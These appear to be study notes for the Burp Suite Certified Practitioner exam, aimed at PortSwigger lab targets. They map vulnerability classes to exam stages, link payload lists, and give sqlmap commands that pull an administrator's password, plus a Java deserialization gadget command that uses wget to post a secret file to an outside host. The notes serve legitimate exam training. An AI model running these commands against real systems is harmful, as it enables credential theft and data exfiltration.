---
description: >-
  BSCP Certification Practical Guide notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: shield
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# BSCP Certification Practical Guide

### BSCP Certification - Cheat Sheet

{% hint style="danger" %}
**BSCP (Burp Suite Certified Practitioner)** is a **PortSwigger** certification that validates advanced skills in **invasive web applications**. \
It assesses the ability to identify and exploit real vulnerabilities using **Burp Suite** in a practical environment. \
This certification is recognized in the field of **cybersecurity** as proof of technical expertise in offensive security.
{% endhint %}

<table data-full-width="false"><thead><tr><th data-type="content-ref"></th><th data-type="checkbox">Stage 1: Get Access to Any User</th><th data-type="checkbox">Stage 2: Privilege Escalation</th><th data-type="checkbox">Stage 3: File System Access Goal</th></tr></thead><tbody><tr><td><a href="injection-sql/">injection-sql</a></td><td>false</td><td>true</td><td>true</td></tr><tr><td><a href="xss/">xss</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="csrf/">csrf</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="clickjacking/">clickjacking</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="dom/">dom</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="cors/">cors</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="xxe/">xxe</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="ssrf/">ssrf</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="query-smuggling/">query-smuggling</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="command-injection/">command-injection</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="ssti/">ssti</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="directory-traversal/">directory-traversal</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="access-control/">access-control</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="authentication/">authentication</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="websockets/">websockets</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="cache-poisoning/">cache-poisoning</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="deserialization/">deserialization</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="information-disclosure/">information-disclosure</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="business-logic/">business-logic</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="host-header/">host-header</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="oauth-authentication/">oauth-authentication</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="uploading-files/">uploading-files</a></td><td>false</td><td>false</td><td>true</td></tr><tr><td><a href="jwt/">jwt</a></td><td>true</td><td>true</td><td>false</td></tr><tr><td><a href="essential-skills/">essential-skills</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="pollution-de-prototype/">pollution-de-prototype</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="graphql/">graphql</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="race-conditions/">race-conditions</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="injection-nosql/">injection-nosql</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="tests-dapi/">tests-dapi</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="attaques-llm-web/">attaques-llm-web</a></td><td>false</td><td>false</td><td>false</td></tr><tr><td><a href="cache-disillusionment/">cache-disillusionment</a></td><td>false</td><td>false</td><td>false</td></tr></tbody></table>

#### Burp Suite — Scan (rappels)

* **Complete domain scan**
* Identify/test **injection points** directly in **Repeater**

***

#### SSRF — Quick Reference

* Cible locale : `localhost:6566`

#### Ressources / Listes Utiles

* **Cheatsheets XSS**

{% embed url="https://portswigger.net/web-security/cross-site-scripting/cheat-sheet" %}

* **usernames**

{% embed url="https://portswigger.net/web-security/authentication/auth-lab-usernames" %}

* **passwords**

{% embed url="https://portswigger.net/web-security/authentication/auth-lab-passwords" %}

* **wordlists**

{% embed url="https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study/tree/main/wordlists" %}

* **payloads**

{% embed url="https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study/blob/main/payloads/README.md" %}

* **sqli**

{% embed url="https://portswigger.net/web-security/sql-injection/cheat-sheet" %}

* **sqlmap**

<details>

<summary>Payload scan</summary>

<pre class="language-bash" data-overflow="wrap"><code class="lang-bash"><strong>sqlmap -u "https://&#x3C;TARGET_HOST>/filtered_search?find=&#x26;organize=5&#x26;order=ASC&#x26;BlogArtist=" \
</strong>  -p order \
  --level=5 \
  --risk=3 \
  --batch \
  --threads=10 \
  --cookie="session=&#x3C;SESSION_COOKIE_VALUE>; _lab=&#x3C;LAB_COOKIE_VALUE>"
</code></pre>

* -dbms=db\_type --force-dbms

</details>

<details>

<summary>Example scan</summary>

{% code overflow="wrap" %}
```bash
sqlmap -u "https://0a1400b40315d2b281a58fd100800004.web-security-academy.net/filtered_search?find=&organize=5&order=ASC&BlogArtist=" \
  -p order \
  --level=5 \
  --risk=3 \
  --batch \
  --threads=10 \
  --sql-query="SELECT password FROM users WHERE username='administrator'" \
  --dbms=PostgreSQL --force-dbms
  --cookie="session=wQNQm4WZ02ejWneR9Pk9jLFj0CyhL6ZK; _lab=46%7cMCwCFFlBvtBGUO72q7EOE9BRElfWPqyZAhQU6FcgzznQodiX5Tl8CsBk3Z%2bI9k1Wq1bc8fahR4IhUOCdfA1mZQupxKDL9hIHaaFhDD0pHN7AryzO0yL91mmU7MQwQB36UQhzJXMmld2gz%2byaV%2fPoyNwaSVS5yLQREbtaTXV15Kv05MM%3d"
```
{% endcode %}

\--columns -T users -D public

\--dump -T users -C username,password

</details>

* **methodology**

{% embed url="https://github.com/TheGetch/Burp-Suite-Certified-Practitioner-Prep/blob/main/Methodology.md" %}

* **java deserialization (java 8) **

```bash
CommonsCollections6 '/usr/bin/wget --post-file /home/carlos/secret https://...'
```

#### Behavioural Assumptions (labs)

* Each application has ** maximum of one active user**, connected either by **user** or by **admin**.
* This user ** returns to the home page every 15 seconds**.
* It **clicks on all links** present in emails sent by the application.
* The operating server and its function **

<figure><img src="../.gitbook/assets/image (69).png" alt=""><figcaption></figcaption></figure>
